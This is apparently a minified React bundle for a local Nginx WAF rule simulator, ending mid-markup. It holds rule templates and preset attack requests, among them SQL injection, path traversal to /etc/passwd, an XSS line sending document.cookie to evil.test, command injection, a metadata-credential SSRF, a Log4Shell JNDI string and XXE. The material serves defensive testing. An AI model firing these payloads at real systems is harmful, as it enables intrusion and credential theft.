import{a as e,n as t,t as n}from"./jsx-runtime-Wy9s6hX0.js";import{t as r}from"./circle-exclamation-point-ClawfcUc.js";import{K as i,L as a}from"./index-IT9SO-XP.js";import{t as o}from"./code-xml-BIriZFFV.js";import{t as s}from"./play-DdrePM7a.js";import{t as c}from"./terminal-s4B2V3qQ.js";import{t as l}from"./trash-CFx6BrYV.js";var u=e(t(),1),d=n(),f={owasp:`# Combined OWASP Core WAF Ruleset,# Preceding # comments are shown as rule descriptions in the trace.,,# Block known malicious IP / CIDR range,deny 198.51.100.0/24;,,# Block dangerous HTTP methods (DELETE),if ($request_method ~* "^DELETE$") { return 405; },,# Block SQL Injection (SQLi) in query string,if ($query_string ~* "(union\\s+select|select\\s+.+\\s+from|or\\s+1=1|or\\s+\\x271\\x27=\\x271|drop\\s+table|sleep\\(\\d+\\)|--)") { return 403; },,# Block SQL Injection (SQLi) in request body,if ($request_body ~* "(union\\s+select|or\\s+1=1|or\\s+\\x271\\x27=\\x271|drop\\s+table|sleep\\(\\d+\\))") { return 403; },,# Block File Injection / LFI & RFI in URI,if ($request_uri ~* "(\\.\\./|\\.\\.\\\\|%2e%2e|/etc/passwd|/etc/shadow|php://|file://|%00|wp-config\\.php)") { return 403; },,# Block Session Stealing / XSS in query string & body,if ($query_string ~* "(<script|javascript:|onerror=|onload=|document\\.cookie|eval\\(|<iframe)") { return 403; },if ($request_body ~* "(<script|javascript:|onerror=|onload=|document\\.cookie|eval\\(|alert\\()") { return 403; },,# Block tampered or malicious Cookie header,if ($http_cookie ~* "(<script|javascript:|document\\.cookie|union\\s+select|--)") { return 403; },,# Block Command Injection (RCE) in query string & body,if ($query_string ~* "(;\\s*(ls|cat|id|whoami|wget|curl)|\\|\\s*(cat|sh|bash)|\\$\\(.+\\)|/bin/sh)") { return 403; },if ($request_body ~* "(;\\s*(ls|cat|id|whoami|wget|curl)|\\|\\s*(cat|sh|bash)|\\$\\(.+\\)|/bin/sh)") { return 403; },,# Block automated vulnerability scanners by User-Agent,if ($http_user_agent ~* "(sqlmap|nikto|nmap|masscan|acunetix|dirbuster)") { return 403; }`.split(`,`).join(`
`),bots:`# Bot & Automated Scanner Blocker

# Block known attacker IP
deny 198.51.100.23;

# Block vulnerability scanners via User-Agent
if ($http_user_agent ~* "(sqlmap|nikto|wpscan|gobuster|hydra|zgrab|nessus|acunetix|dirbuster|nuclei)") { return 403; }

# Rate-limit generic CLI clients and scrapers
if ($http_user_agent ~* "^(curl|wget|python-requests|go-http-client|scrapy|libwww-perl)") { return 429; }

# Block empty User-Agent header
if ($http_user_agent ~* "^$") { return 403; }`,allowlist:`# Strict IP Allowlist (Zero Trust Internal Only)

# Allow loopback and RFC1918 private networks
allow 127.0.0.1;
allow 10.0.0.0/8;
allow 192.168.0.0/16;

# Deny all other client IPs
deny all;

# Still block SQLi attempts from internal hosts
if ($query_string ~* "(union\\s+select|drop\\s+table)") { return 403; }`,methods:`# HTTP Method / Verb Restriction Template

# Allow only standard read/write methods; block TRACE/TRACK/CONNECT/DEBUG
if ($request_method ~* "^(TRACE|TRACK|CONNECT|DEBUG|PROPFIND|MKCOL)$") { return 405; }

# Protect destructive DELETE calls unless strictly needed
if ($request_method ~* "^DELETE$") { return 405; }

# Restrict PUT/PATCH on sensitive static paths
if ($uri ~* "\\.(html|css|js|png|jpg|svg)$") { return 405; }`,sensitive:`# Sensitive Files, Dotfiles & Backup Leak Protection

# Block dotfiles (.env, .git, .htaccess, .aws, .ssh)
if ($uri ~* "/\\.(env|git|svn|hg|htaccess|htpasswd|aws|ssh|docker|DS_Store)") { return 404; }

# Block backup archives and database dumps
if ($uri ~* "\\.(bak|old|orig|save|swp|sql|sqlite|dump|tar\\.gz|zip|7z)$") { return 403; }

# Block framework/config files and actuator debug endpoints
if ($uri ~* "(composer\\.json|package-lock\\.json|web\\.config|settings\\.py|/actuator/|/server-status|/phpinfo\\.php)") { return 404; }`,wordpress:`# WordPress Hardening Template

# Block xmlrpc.php (brute-force & DDoS amplification)
if ($uri ~* "^/xmlrpc\\.php$") { return 403; }

# Protect wp-config.php and readme/license info leaks
if ($uri ~* "(wp-config\\.php|readme\\.html|license\\.txt|/wp-content/debug\\.log)") { return 404; }

# Block direct PHP execution inside wp-content/uploads
if ($uri ~* "^/wp-content/uploads/.+\\.php$") { return 403; }

# Block author enumeration via ?author=1
if ($query_string ~* "(^|&)author=\\d+") { return 403; }

# Block WPScan and common WP exploit bots
if ($http_user_agent ~* "(wpscan|joomscan|nikto|sqlmap)") { return 403; }`,sqli:`# SQL Injection (SQLi) Protection Template

# Block UNION SELECT, tautologies, comments, and time-based SQLi in query string
if ($query_string ~* "(union\\s+(all\\s+)?select|select\\s+.+\\s+from|or\\s+1=1|or\\s+\\x271\\x27=\\x271|and\\s+1=1|drop\\s+table|sleep\\(\\d+\\)|benchmark\\(|--)") { return 403; }

# Block SQLi patterns in full request URI
if ($request_uri ~* "(union\\s+select|or\\s+1=1|drop\\s+table)") { return 403; }

# Block SQLi payloads inside POST/PUT request body
if ($request_body ~* "(union\\s+(all\\s+)?select|or\\s+1=1|or\\s+\\x271\\x27=\\x271|drop\\s+table|sleep\\(\\d+\\)|waitfor\\s+delay|--)") { return 403; }

# Block SQLi tampering inside Cookie headers
if ($http_cookie ~* "(union\\s+select|or\\s+1=1|--)") { return 403; }`,lfi:`# File Injection (LFI / RFI) Protection Template

# Block directory traversal (../ or ..\\ and URL-encoded variants)
if ($request_uri ~* "(\\.\\./|\\.\\.\\\\|%2e%2e%2f|%2e%2e\\\\)") { return 403; }

# Block sensitive OS & application configuration files
if ($request_uri ~* "(/etc/passwd|/etc/shadow|/etc/hosts|boot\\.ini|win\\.ini|wp-config\\.php|/\\.env|/\\.git)") { return 403; }

# Block PHP/file stream wrappers and remote inclusion attempts
if ($query_string ~* "(php://|file://|expect://|zip://|data://|https?://.+\\.(php|txt))") { return 403; }

# Block null byte injection (%00)
if ($request_uri ~* "%00") { return 403; }

# Block LFI payloads in request body
if ($request_body ~* "(\\.\\./|/etc/passwd|php://|file://|wp-config\\.php)") { return 403; }`,xss:`# Session Stealing & XSS Protection Template

# Block script tags, JS handlers, and document.cookie theft in query string
if ($query_string ~* "(<script|javascript:|vbscript:|onerror=|onload=|onclick=|document\\.cookie|eval\\(|<iframe)") { return 403; }

# Block XSS and cookie/storage theft in request body
if ($request_body ~* "(<script|javascript:|onerror=|onload=|document\\.cookie|localStorage|sessionStorage|eval\\(|alert\\()") { return 403; }

# Block session fixation via query parameters
if ($query_string ~* "(PHPSESSID=|JSESSIONID=|session_id=|auth_token=)") { return 403; }

# Block malicious script payloads inside Cookie header
if ($http_cookie ~* "(<script|javascript:|document\\.cookie|eval\\()") { return 403; }`,rce:`# Command Injection (RCE) Protection Template

# Block shell chaining and pipe execution in query string
if ($query_string ~* "(;\\s*(ls|cat|id|whoami|uname|pwd|nc|wget|curl)|\\|\\s*(ls|cat|sh|bash|nc)|&&\\s*(ls|cat|id|whoami))") { return 403; }

# Block subshell substitution $(...) and /bin/sh in query string
if ($query_string ~* "(\\$\\(.+\\)|/bin/(sh|bash|dash))") { return 403; }

# Block command injection payloads in request body
if ($request_body ~* "(;\\s*(ls|cat|id|whoami|wget|curl)|\\|\\s*(cat|sh|bash)|\\$\\(.+\\)|/bin/(sh|bash))") { return 403; }

# Block Shellshock-style User-Agent header
if ($http_user_agent ~* "\\(\\)\\s*\\{\\s*:;\\s*\\};") { return 403; }`,ssrf:`# SSRF (Server-Side Request Forgery) Defense Template

# Block cloud instance metadata endpoints (AWS/GCP/Azure)
if ($query_string ~* "(169\\.254\\.169\\.254|metadata\\.google\\.internal|100\\.100\\.100\\.200)") { return 403; }
if ($request_body ~* "(169\\.254\\.169\\.254|metadata\\.google\\.internal|100\\.100\\.100\\.200)") { return 403; }

# Block loopback & internal RFC1918 URLs passed inside query parameters
if ($query_string ~* "(https?://(localhost|127\\.0\\.0\\.1|0\\.0\\.0\\.0|10\\.|192\\.168\\.|172\\.(1[6-9]|2\\d|3[01])\\.))") { return 403; }
if ($request_body ~* "(https?://(localhost|127\\.0\\.0\\.1|0\\.0\\.0\\.0|10\\.|192\\.168\\.|172\\.(1[6-9]|2\\d|3[01])\\.))") { return 403; }

# Block dangerous non-HTTP schemes used for SSRF pivoting
if ($query_string ~* "(gopher://|dict://|ldap://|ftp://|file://)") { return 403; }`,xxe_ssti:`# XXE (XML External Entity) & SSTI (Template Injection) Defense

# Block XML DOCTYPE / ENTITY / SYSTEM external file reads
if ($request_body ~* "(<!DOCTYPE|<!ENTITY|SYSTEM\\s+\\x22file://|SYSTEM\\s+\\x22http://)") { return 403; }

# Block Jinja2 / Twig / Freemarker / Spring EL template expressions
if ($query_string ~* "(\\{\\{.+\\}\\}|\\{%\\s*.+\\s*%\\}|\\$\\{.+\\}|#\\{.+\\})") { return 403; }
if ($request_body ~* "(\\{\\{\\s*(config|self|cycler|request|7\\*7)|\\$\\{\\s*(7\\*7|T\\())") { return 403; }`,log4j:`# Log4j / Log4Shell (CVE-2021-44228) JNDI Defense

# Block \${jndi:...} in URI, query string, User-Agent, Cookie, and body
if ($request_uri ~* "(\\$\\{jndi:|%24%7bjndi:|jndi:(ldap|rmi|dns|ldaps|iiop|corba)://)") { return 403; }
if ($http_user_agent ~* "(\\$\\{.*j.*n.*d.*i.*:|\\$\\{lower:|\\$\\{upper:|\\$\\{env:)") { return 403; }
if ($http_cookie ~* "(\\$\\{jndi:|\\$\\{lower:|\\$\\{env:)") { return 403; }
if ($request_body ~* "(\\$\\{jndi:|jndi:(ldap|rmi|dns)://)") { return 403; }`,api_graphql:`# API & GraphQL Abuse Protection Template

# Block GraphQL introspection queries in production
if ($request_body ~* "(__schema|__type\\s*\\(|IntrospectionQuery)") { return 403; }
if ($query_string ~* "(__schema|__type)") { return 403; }

# Block NoSQL injection operators ($ne, $gt, $where, $regex) in API bodies
if ($request_body ~* "(\\$where|\\$ne|\\$gt|\\$gte|\\$regex)") { return 403; }

# Block prototype pollution keys in JSON payloads
if ($request_body ~* "(__proto__|constructor\\.prototype)") { return 403; }

# Restrict unsupported HTTP TRACE/TRACK methods on APIs
if ($request_method ~* "^(TRACE|TRACK)$") { return 405; }`,enterprise:`# Hardened Enterprise All-in-One WAF Ruleset

# 1. Block malicious IP ranges & dangerous HTTP methods
deny 198.51.100.0/24;
if ($request_method ~* "^(TRACE|TRACK|CONNECT|DEBUG)$") { return 405; }

# 2. Block dotfiles, backups, and secret endpoints
if ($uri ~* "/\\.(env|git|aws|ssh|htaccess)|\\.(bak|sql|dump|zip)$") { return 404; }

# 3. Block Log4Shell / JNDI attacks across all vectors
if ($request_uri ~* "(\\$\\{jndi:|%24%7bjndi:)") { return 403; }
if ($http_user_agent ~* "(\\$\\{jndi:|\\$\\{lower:|\\$\\{env:)") { return 403; }

# 4. Block SQL Injection (SQLi)
if ($query_string ~* "(union\\s+select|or\\s+1=1|or\\s+\\x271\\x27=\\x271|drop\\s+table|sleep\\(\\d+\\)|--)") { return 403; }
if ($request_body ~* "(union\\s+select|or\\s+1=1|drop\\s+table|sleep\\(\\d+\\))") { return 403; }

# 5. Block LFI / RFI / Path Traversal
if ($request_uri ~* "(\\.\\./|\\.\\.\\\\|%2e%2e|/etc/passwd|/etc/shadow|php://|file://|%00)") { return 403; }

# 6. Block XSS & Session Stealing
if ($query_string ~* "(<script|javascript:|onerror=|onload=|document\\.cookie)") { return 403; }
if ($request_body ~* "(<script|javascript:|onerror=|document\\.cookie)") { return 403; }
if ($http_cookie ~* "(<script|javascript:|union\\s+select|--)") { return 403; }

# 7. Block Command Injection (RCE)
if ($query_string ~* "(;\\s*(ls|cat|id|whoami|wget|curl)|\\|\\s*(cat|sh|bash)|\\$\\(.+\\)|/bin/sh)") { return 403; }

# 8. Block SSRF, XXE & SSTI
if ($query_string ~* "(169\\.254\\.169\\.254|metadata\\.google\\.internal|gopher://|dict://)") { return 403; }
if ($request_body ~* "(<!DOCTYPE|<!ENTITY|169\\.254\\.169\\.254|\\{\\{\\s*config|__proto__)") { return 403; }

# 9. Block automated scanners
if ($http_user_agent ~* "(sqlmap|nikto|nmap|wpscan|acunetix|dirbuster|nuclei)") { return 403; }`,clear:`# Blank WAF Config
# Add allow/deny or if ($var ~* "regex") { return 403; } rules below.
`},p=[{label:`Common:`,items:[{id:`owasp`,label:`OWASP Core`,tone:`emerald`},{id:`bots`,label:`Bot Blocker`},{id:`allowlist`,label:`IP Allowlist`},{id:`methods`,label:`HTTP Methods`},{id:`sensitive`,label:`Dotfiles & Secrets`},{id:`wordpress`,label:`WordPress`}]},{label:`Injection:`,items:[{id:`sqli`,label:`SQL Injection`,tone:`rose`},{id:`lfi`,label:`File Injection (LFI/RFI)`,tone:`orange`},{id:`xss`,label:`Session / XSS`,tone:`amber`},{id:`rce`,label:`Command (RCE)`,tone:`purple`}]},{label:`Advanced:`,items:[{id:`ssrf`,label:`SSRF Defense`,tone:`sky`},{id:`xxe_ssti`,label:`XXE & SSTI`,tone:`sky`},{id:`log4j`,label:`Log4j / JNDI`,tone:`rose`},{id:`api_graphql`,label:`API & GraphQL`,tone:`purple`},{id:`enterprise`,label:`Enterprise Strict`,tone:`emerald`},{id:`clear`,label:`Clear`,tone:`ghost`}]}],m={normal:{method:`GET`,uri:`/api/v1/products`,query:`category=books&page=1`,ip:`10.0.0.42`,cookie:`session_id=abc123def456; theme=dark`,ua:`Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36`,body:``},bot:{method:`GET`,uri:`/login.php`,query:`id=1`,ip:`203.0.113.99`,cookie:``,ua:`sqlmap/1.7.11#stable (https://sqlmap.org)`,body:``},blocked_ip:{method:`GET`,uri:`/index.html`,query:``,ip:`198.51.100.23`,cookie:`session_id=abc123def456`,ua:`Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0`,body:``},dotfile:{method:`GET`,uri:`/.env`,query:``,ip:`203.0.113.41`,cookie:``,ua:`curl/8.4.0`,body:``},wp_probe:{method:`GET`,uri:`/xmlrpc.php`,query:``,ip:`203.0.113.64`,cookie:``,ua:`WPScan v3.8.25`,body:``},sqli:{method:`GET`,uri:`/api/v1/users`,query:`id=105' UNION SELECT username, password FROM users--`,ip:`203.0.113.55`,cookie:`session_id=abc123def456`,ua:`Mozilla/5.0 (X11; Linux x86_64) Chrome/120.0.0.0 Safari/537.36`,body:``},lfi:{method:`GET`,uri:`/download`,query:`file=../../../../etc/passwd`,ip:`203.0.113.88`,cookie:`session_id=abc123def456`,ua:`Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0`,body:``},xss:{method:`POST`,uri:`/api/v1/comments`,query:``,ip:`203.0.113.55`,cookie:`session_id=abc123def456`,ua:`Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15`,body:`{"author":"eve","comment":"<script>fetch(\\"https://evil.test/?c=\\"+document.cookie)<\/script>"}`},rce:{method:`GET`,uri:`/api/v1/ping`,query:`host=8.8.8.8; cat /etc/shadow`,ip:`203.0.113.77`,cookie:`session_id=abc123def456`,ua:`Mozilla/5.0 (X11; Linux x86_64) Chrome/120.0.0.0`,body:``},ssrf:{method:`GET`,uri:`/api/v1/fetch`,query:`url=http://169.254.169.254/latest/meta-data/iam/security-credentials/`,ip:`203.0.113.91`,cookie:`session_id=abc123def456`,ua:`Mozilla/5.0 (X11; Linux x86_64) Chrome/120.0.0.0`,body:``},log4j:{method:`GET`,uri:`/api/v1/status`,query:``,ip:`203.0.113.120`,cookie:``,ua:"${jndi:ldap://evil.test:1389/a}",body:``},xxe:{method:`POST`,uri:`/api/v1/xml`,query:``,ip:`203.0.113.130`,cookie:`session_id=abc123def456`,ua:`Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0`,body:`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>`},ssti:{method:`GET`,uri:`/search`,query:`q={{7*7}}`,ip:`203.0.113.140`,cookie:`session_id=abc123def456`,ua:`Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0`,body:``}},h=[{label:`Basic:`,items:[{id:`normal`,label:`Normal`,tone:`emerald`},{id:`bot`,label:`Bad Bot`},{id:`blocked_ip`,label:`Blocked IP`},{id:`dotfile`,label:`.env Probe`},{id:`wp_probe`,label:`WP Probe`}]},{label:`Attacks:`,items:[{id:`sqli`,label:`SQLi`,tone:`rose`},{id:`lfi`,label:`LFI`,tone:`orange`},{id:`xss`,label:`XSS/Cookie`,tone:`amber`},{id:`rce`,label:`RCE`,tone:`purple`},{id:`ssrf`,label:`SSRF`,tone:`sky`},{id:`log4j`,label:`Log4j`,tone:`rose`},{id:`xxe`,label:`XXE`,tone:`sky`},{id:`ssti`,label:`SSTI`,tone:`purple`}]}],g={200:`OK`,400:`Bad Request`,401:`Unauthorized`,403:`Forbidden`,404:`Not Found`,405:`Method Not Allowed`,429:`Too Many Requests`,444:`No Response`,500:`Internal Server Error`};function _(e){if(typeof e!=`string`)return null;let t=e.trim().split(`.`);if(t.length!==4)return null;let n=0;for(let e=0;e<4;e++){if(!/^\d{1,3}$/.test(t[e]))return null;let r=parseInt(t[e],10);if(r<0||r>255)return null;n=(n<<8)+r}return n>>>0}function v(e,t){if(!t)return!1;if(t.toLowerCase()===`all`)return!0;let n=_(e);if(n===null)return!1;if(t.includes(`/`)){let e=t.split(`/`);if(e.length!==2)return!1;let r=_(e[0]);if(r===null||!/^\d{1,2}$/.test(e[1]))return!1;let i=parseInt(e[1],10);if(i<0||i>32)return!1;let a=i===0?0:-1<<32-i>>>0;return(n&a)===(r&a)}let r=_(t);return r!==null&&n===r}function y(e){let t=[],n=[],r=String(e||``).split(/\r?\n/),i=``;for(let e=0;e<r.length;e++){let a=e+1,o=r[e].trim();if(!o){i=``;continue}if(o.startsWith(`#`)){i=o.replace(/^#+\s*/,``).trim();continue}let s=o.match(/^(allow|deny)\s+([^\s;]+)\s*;?$/i);if(s){t.push({type:`ip`,action:s[1].toLowerCase(),target:s[2],line:a,raw:o,description:i}),i=``;continue}let c=o.match(/^if\s*\(\s*(\$[a-zA-Z0-9_]+)\s*(~\*?)\s*"(.+)"\s*\)\s*\{\s*return\s+(\d{3})\s*;?\s*\}$/i);if(c){let e=c[1].toLowerCase(),r=c[2],s=c[3],l=parseInt(c[4],10),u=r===`~`?``:`i`;try{let n=new RegExp(s,u);t.push({type:`regex`,variable:e,operator:r,pattern:s,regex:n,statusCode:l,line:a,raw:o,description:i})}catch(e){let t=e instanceof Error?e.message:String(e);n.push(`Line ${a}: Invalid regex "${s}" — ${t}`)}i=``}else n.push(`Line ${a}: Unrecognized rule syntax: ${o}`),i=``}return{rules:t,warnings:n}}function b(e,t,n){return!e||t<0||n<=0?e||``:(0,d.jsxs)(d.Fragment,{children:[e.slice(0,t),(0,d.jsx)(`span`,{className:`nws-match-highlight`,children:e.slice(t,t+n)}),e.slice(t+n)]})}function x(){let e=(0,u.useRef)(null),[t,n]=(0,u.useState)(f.owasp),[_,x]=(0,u.useState)({...m.normal}),[S,C]=(0,u.useState)(null),[w,T]=(0,u.useState)(`access`),[E,D]=(0,u.useState)([]),{rules:O,warnings:k}=(0,u.useMemo)(()=>y(t),[t]),A=(0,u.useMemo)(()=>{let e=t.split(/\r?\n/).length;return Array.from({length:e},(e,t)=>String(t+1)).join(`
`)},[t]),j=(0,u.useCallback)(e=>{let t=performance.now(),n=e.method.trim().toUpperCase(),r=e.uri.trim()||`/`,i=e.query.trim().replace(/^\?/,``),a=i?`${r}?${i}`:r,o=e.ip.trim(),s=e.cookie,c=e.ua,l=e.body,u={$request_method:n,$uri:r,$request_uri:a,$query_string:i,$args:i,$remote_addr:o,$http_cookie:s,$http_user_agent:c,$request_body:l},d=!1,f=200,p=!1,m=null,h=``,_=``,y=-1,b=0,x=[];for(let e of O)if(e.type===`ip`){if(p){x.push({kind:`pass`,rule:e,text:`Skipped (IP already decided by earlier rule)`});continue}if(v(o,e.target)){if(p=!0,e.action===`deny`){d=!0,f=403,m=e,h=`$remote_addr`,_=o,y=0,b=o.length,x.push({kind:`block`,rule:e,text:`$remote_addr "${o}" matched deny ${e.target}`});break}x.push({kind:`allow`,rule:e,text:`$remote_addr "${o}" matched allow ${e.target}`})}else x.push({kind:`pass`,rule:e,text:`$remote_addr "${o}" did not match ${e.action} ${e.target}`})}else{let t=Object.prototype.hasOwnProperty.call(u,e.variable)?u[e.variable]:``,n=null;try{n=e.regex.exec(t)}catch(t){let n=t instanceof Error?t.message:String(t);x.push({kind:`pass`,rule:e,text:`Regex execution error: ${n}`});continue}if(n){d=!0,f=e.statusCode,m=e,h=e.variable,_=t,y=n.index,b=n[0].length,x.push({kind:`block`,rule:e,text:`${e.variable} matched /${e.pattern}/ -> return ${e.statusCode}`});break}x.push({kind:`pass`,rule:e,text:`${e.variable} did not match`})}let S=(performance.now()-t).toFixed(2),w=g[f]||`Blocked`,T=new Date,E=`${o} - - [${T.toUTCString().replace(`GMT`,`+0000`)}] "${n} ${a} HTTP/1.1" ${f} ${d?548:1842} "-" "${c}"`,k=`-- no errors recorded for this request --`;d&&m&&(k=`${T.toISOString().replace(`T`,` `).slice(0,19)} [error] 1024#1024: *42 ${m.type===`ip`?`access forbidden by rule (line ${m.line}: ${m.raw})`:`WAF rule blocked ${h} (line ${m.line}${m.description?` - ${m.description}`:``})`}, client: ${o}, server: local.waf.test, request: "${n} ${a} HTTP/1.1"`),C({blocked:d,statusCode:f,statusLabel:w,matchedRule:m,matchedVar:h,matchedValue:_,matchIndex:y,matchLength:b,trace:x,elapsed:S,accessLog:E,errorLog:k});let A={time:T.toLocaleTimeString(),method:n,uri:r,query:i,fullRequestUri:a,ip:o,cookie:s,ua:c,body:l,blocked:d,statusCode:f,ruleSummary:m?`L${m.line} ${h}`:`None`};D(e=>[A,...e].slice(0,50))},[O]),M=e=>{let t=m[e];t&&(x({...t}),j(t))},N=e=>{let t={method:e.method,uri:e.uri,query:e.query,ip:e.ip,cookie:e.cookie,ua:e.ua,body:e.body};x(t),j(t)},P=`${O.length} active rule${O.length===1?``:`s`}`,F=S!==null&&S.blocked&&(S.statusCode===429||S.statusCode===404||S.statusCode===405),I=S?S.blocked?F?`warn`:`block`:`allow`:``;return(0,d.jsxs)(`div`,{className:`nws-root`,children:[(0,d.jsxs)(`div`,{className:`nws-toolbar`,children:[(0,d.jsxs)(`div`,{className:`nws-status-group`,children:[(0,d.jsxs)(`div`,{className:`nws-status-pill`,children:[(0,d.jsx)(`span`,{className:`nws-dot`}),(0,d.jsx)(`span`,{children:`Run Locally / Zero Backend`})]}),(0,d.jsx)(`span`,{className:`nws-rule-badge nws-mono`,children:P})]}),(0,d.jsx)(`div`,{className:`nws-actions`,children:(0,d.jsxs)(`button`,{type:`button`,className:`nws-btn nws-btn-emerald`,onClick:()=>j(_),children:[(0,d.jsx)(s,{size:13}),`Test Request`]})})]}),(0,d.jsxs)(`div`,{className:`nws-split-grid`,children:[(0,d.jsxs)(`section`,{className:`nws-panel`,children:[(0,d.jsxs)(`div`,{className:`nws-panel-header`,children:[(0,d.jsxs)(`div`,{className:`nws-panel-title`,children:[(0,d.jsx)(o,{size:15,className:`nws-icon-sky`}),(0,d.jsx)(`span`,{children:`nginx-waf.conf`})]}),(0,d.jsx)(`span`,{className:`nws-parser-status nws-mono${k.length>0?` warn`:``}`,children:k.length>0?`${O.length} rules · ${k.length} warn`:`${P} · OK`})]}),(0,d.jsx)(`div`,{className:`nws-panel-toolbar`,children:p.map(e=>(0,d.jsxs)(`div`,{className:`nws-toolbar-row`,children:[(0,d.jsx)(`span`,{className:`nws-toolbar-label`,children:e.label}),e.items.map(e=>(0,d.jsx)(`button`,{type:`button`,className:`nws-chip${e.tone?` ${e.tone}`:``}`,onClick:()=>n(f[e.id]??``),children:e.label},e.id))]},e.label))}),(0,d.jsxs)(`div`,{className:`nws-editor-wrap`,children:[(0,d.jsx)(`div`,{ref:e,className:`nws-line-numbers nws-mono`,"aria-hidden":`true`,children:A}),(0,d.jsx)(`textarea`,{className:`nws-code-textarea nws-mono`,spellCheck:!1,autoComplete:`off`,autoCorrect:`off`,autoCapitalize:`off`,placeholder:`# Add Nginx WAF rules here...`,value:t,onChange:e=>n(e.target.value),onScroll:t=>{e.current&&(e.current.scrollTop=t.currentTarget.scrollTop)}})]}),k.length>0&&(0,d.jsx)(`div`,{className:`nws-parser-warnings nws-mono`,children:k.map((e,t)=>(0,d.jsxs)(`div`,{children:[`! `,e]},t))}),(0,d.jsxs)(`div`,{className:`nws-syntax-ref`,children:[(0,d.jsx)(`span`,{children:(0,d.jsx)(`code`,{className:`nws-mono`,children:`allow/deny <ip|cidr|all>;`})}),(0,d.jsx)(`span`,{children:(0,d.jsx)(`code`,{className:`nws-mono`,children:`if ($var ~* "regex") { return 403; }`})}),(0,d.jsxs)(`span`,{children:[`Vars: `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$uri`}),`, `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$request_uri`}),`,`,` `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$query_string`}),`, `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$args`}),`,`,` `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$http_user_agent`}),`, `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$http_cookie`}),`,`,` `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$request_body`}),`, `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$remote_addr`}),`,`,` `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$request_method`})]})]})]}),(0,d.jsxs)(`section`,{className:`nws-panel`,children:[(0,d.jsxs)(`div`,{className:`nws-panel-header`,children:[(0,d.jsxs)(`div`,{className:`nws-panel-title`,children:[(0,d.jsx)(c,{size:15,className:`nws-icon-emerald`}),(0,d.jsx)(`span`,{children:`HTTP Request Tester`})]}),(0,d.jsx)(`span`,{className:`nws-meta-mono nws-mono`,children:`Simulated client`})]}),(0,d.jsx)(`div`,{className:`nws-panel-toolbar`,children:h.map(e=>(0,d.jsxs)(`div`,{className:`nws-toolbar-row`,children:[(0,d.jsx)(`span`,{className:`nws-toolbar-label`,children:e.label}),e.items.map(e=>(0,d.jsx)(`button`,{type:`button`,className:`nws-chip${e.tone?` ${e.tone}`:``}`,onClick:()=>M(e.id),children:e.label},e.id))]},e.label))}),(0,d.jsxs)(`div`,{className:`nws-form-body`,children:[(0,d.jsxs)(`div`,{className:`nws-form-row-method`,children:[(0,d.jsxs)(`div`,{className:`nws-field`,children:[(0,d.jsx)(`label`,{htmlFor:`nws-method`,children:`HTTP Method`}),(0,d.jsxs)(`select`,{id:`nws-method`,className:`nws-select nws-mono`,value:_.method,onChange:e=>x(t=>({...t,method:e.target.value})),children:[(0,d.jsx)(`option`,{value:`GET`,children:`GET`}),(0,d.jsx)(`option`,{value:`POST`,children:`POST`}),(0,d.jsx)(`option`,{value:`PUT`,children:`PUT`}),(0,d.jsx)(`option`,{value:`DELETE`,children:`DELETE`}),(0,d.jsx)(`option`,{value:`PATCH`,children:`PATCH`}),(0,d.jsx)(`option`,{value:`TRACE`,children:`TRACE`}),(0,d.jsx)(`option`,{value:`OPTIONS`,children:`OPTIONS`})]})]}),(0,d.jsxs)(`div`,{className:`nws-field`,children:[(0,d.jsxs)(`label`,{htmlFor:`nws-uri`,children:[`Request URL / URI `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$uri`})]}),(0,d.jsx)(`input`,{id:`nws-uri`,type:`text`,className:`nws-input nws-mono`,value:_.uri,onChange:e=>x(t=>({...t,uri:e.target.value}))})]})]}),(0,d.jsxs)(`div`,{className:`nws-field`,children:[(0,d.jsxs)(`label`,{htmlFor:`nws-query`,children:[`Query String `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$query_string`}),` /`,` `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$args`})]}),(0,d.jsx)(`input`,{id:`nws-query`,type:`text`,className:`nws-input nws-mono`,placeholder:`id=1&search=hello`,value:_.query,onChange:e=>x(t=>({...t,query:e.target.value}))})]}),(0,d.jsxs)(`div`,{className:`nws-form-row`,children:[(0,d.jsxs)(`div`,{className:`nws-field`,children:[(0,d.jsxs)(`label`,{htmlFor:`nws-ip`,children:[`Source IP `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$remote_addr`})]}),(0,d.jsx)(`input`,{id:`nws-ip`,type:`text`,className:`nws-input nws-mono`,placeholder:`192.168.1.10`,value:_.ip,onChange:e=>x(t=>({...t,ip:e.target.value}))})]}),(0,d.jsxs)(`div`,{className:`nws-field`,children:[(0,d.jsxs)(`label`,{htmlFor:`nws-cookie`,children:[`Cookie / Session Header `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$http_cookie`})]}),(0,d.jsx)(`input`,{id:`nws-cookie`,type:`text`,className:`nws-input nws-mono`,placeholder:`PHPSESSID=...; auth=...`,value:_.cookie,onChange:e=>x(t=>({...t,cookie:e.target.value}))})]})]}),(0,d.jsxs)(`div`,{className:`nws-field`,children:[(0,d.jsxs)(`label`,{htmlFor:`nws-ua`,children:[`User-Agent `,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$http_user_agent`})]}),(0,d.jsx)(`input`,{id:`nws-ua`,type:`text`,className:`nws-input nws-mono`,value:_.ua,onChange:e=>x(t=>({...t,ua:e.target.value}))})]}),(0,d.jsxs)(`div`,{className:`nws-field`,children:[(0,d.jsxs)(`label`,{htmlFor:`nws-body`,children:[`Request Body / Payload 